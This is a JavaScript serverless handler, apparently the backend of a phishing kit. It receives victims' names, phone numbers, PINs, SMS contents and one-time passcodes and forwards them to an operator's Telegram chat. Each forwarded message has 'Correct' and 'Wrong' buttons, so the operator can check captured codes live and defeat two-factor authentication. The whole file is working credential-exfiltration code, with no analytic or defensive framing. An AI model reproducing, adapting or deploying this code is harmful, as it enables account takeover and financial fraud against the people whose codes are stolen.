module.exports = async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
  if (req.method === 'OPTIONS') return res.status(200).end();

  const BOT_TOKEN = (process.env.TELEGRAM_BOT_TOKEN || '').trim();
  const CHAT_ID = (process.env.TELEGRAM_CHAT_ID || '').trim();

  if (req.method === 'GET' && req.query && req.query.test) {
    if (!BOT_TOKEN || !CHAT_ID) return res.status(500).json({ ok: false, error: 'Missing env vars' });
    try {
      const tgRes = await fetch('https://api.telegram.org/bot' + BOT_TOKEN + '/sendMessage', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: CHAT_ID, text: '✅ TEST OK from Vercel — connected!' })
      });
      const data = await tgRes.json();
      return res.status(tgRes.ok ? 200 : 502).json({ ok: !!(data && data.ok), telegram: data });
    } catch (err) {
      return res.status(500).json({ ok: false, error: err.message });
    }
  }

  if (req.method !== 'POST') return res.status(405).json({ ok: false, error: 'Method not allowed' });
  if (!BOT_TOKEN || !CHAT_ID) return res.status(500).json({ ok: false, error: 'Missing env vars' });

  let raw = '';
  try {
    if (typeof req.body === 'string') raw = req.body;
    else if (req.body && typeof req.body === 'object') raw = JSON.stringify(req.body);
    else {
      raw = await new Promise(function (resolve, reject) {
        let data = '';
        req.on('data', function (chunk) { data += chunk; });
        req.on('end', function () { resolve(data); });
        req.on('error', reject);
      });
    }
  } catch (err) {
    return res.status(400).json({ ok: false, error: 'Could not read body' });
  }

  let payload = {};
  try { payload = raw ? JSON.parse(raw) : {}; }
  catch (e) { return res.status(400).json({ ok: false, error: 'Invalid JSON' }); }

  if (payload.action === 'verification') {
    const sid = payload.sessionId;
    const kind = payload.kind;
    const fields = payload.fields || {};
    if (!sid || !kind) return res.status(400).json({ ok: false, error: 'Missing fields' });

    const host = req.headers.host || process.env.VERCEL_URL || 'localhost';
    const base = host.startsWith('http') ? host : ('https://' + host);
    const correctUrl = base + '/api/decision?sid=' + encodeURIComponent(sid) + '&d=correct';
    const wrongUrl = base + '/api/decision?sid=' + encodeURIComponent(sid) + '&d=wrong';

    const name = fields.name || 'N/A';
    const phone = fields.phone || 'N/A';
    let text = '';

    if (kind === 'pin') {
      text =
        '🔐 *PIN VERIFICATION*\n' +
        '━━━━━━━━━━━━━━━━━━━\n' +
        '*Name:* ' + name + '\n' +
        '*Phone:* ' + phone + '\n' +
        '━━━━━━━━━━━━━━━━━━━\n' +
        '*PIN:* ' + (fields.pin || '') + '\n' +
        '*SID:* `' + sid + '`\n' +
        '*Status:* Pending ⏳';
    } else if (kind === 'sms') {
      const safeSms = String(fields.sms || '').replace(/```/g, "'''");
      text =
        '📩 *SMS VERIFICATION*\n' +
        '━━━━━━━━━━━━━━━━━━━\n' +
        '*Name:* ' + name + '\n' +
        '*Phone:* ' + phone + '\n' +
        '*PIN:* ' + (fields.pin || '') + '\n' +
        '*SID:* `' + sid + '`\n' +
        '━━━━━━━━━━━━━━━━━━━\n' +
        '*SMS Content:*\n```\n' + safeSms + '\n```\n' +
        '*Status:* Pending ⏳';
    } else if (kind === 'otp') {
      text =
        '🔑 *OTP CODE VERIFICATION*\n' +
        '━━━━━━━━━━━━━━━━━━━\n' +
        '*Name:* ' + name + '\n' +
        '*Phone:* ' + phone + '\n' +
        '*SID:* `' + sid + '`\n' +
        '━━━━━━━━━━━━━━━━━━━\n' +
        '*Code:* ' + (fields.otp || '') + '\n' +
        '*Attempt:* ' + (fields.attempt || 1) + '\n' +
        '*Status:* Pending ⏳';
    }

    const replyMarkup = {
      inline_keyboard: [
        [
          { text: '✅ Correct', url: correctUrl },
          { text: '❌ Wrong', url: wrongUrl }
        ]
      ]
    };

    try {
      const tgRes = await fetch('https://api.telegram.org/bot' + BOT_TOKEN + '/sendMessage', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: text,
          parse_mode: 'Markdown',
          reply_markup: replyMarkup
        })
      });
      const data = await tgRes.json();
      if (!tgRes.ok || !data.ok) return res.status(502).json({ ok: false, telegram: data });
      return res.status(200).json({ ok: true, sessionId: sid, message_id: data.result && data.result.message_id });
    } catch (err) {
      return res.status(500).json({ ok: false, error: err.message });
    }
  }

  let text = payload.text ? String(payload.text) : '';
  if (!text) return res.status(400).json({ ok: false, error: 'No text' });
  if (text.length > 4096) text = text.slice(0, 4093) + '...';

  const parseMode = payload.parse_mode || null;
  const tgUrl = 'https://api.telegram.org/bot' + BOT_TOKEN + '/sendMessage';
  const attempts = parseMode
    ? [{ parse_mode: parseMode, text: text }, { text: text }]
    : [{ text: text }];

  let lastResult = null;
  for (let i = 0; i < attempts.length; i++) {
    try {
      const body = { chat_id: CHAT_ID, text: attempts[i].text };
      if (attempts[i].parse_mode) body.parse_mode = attempts[i].parse_mode;
      const tgRes = await fetch(tgUrl, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(body)
      });
      const data = await tgRes.json();
      lastResult = data;
      if (tgRes.ok && data && data.ok) return res.status(200).json({ ok: true, telegram: data });
    } catch (err) { /* continue */ }
  }
  return res.status(502).json({ ok: false, telegram: lastResult });
};
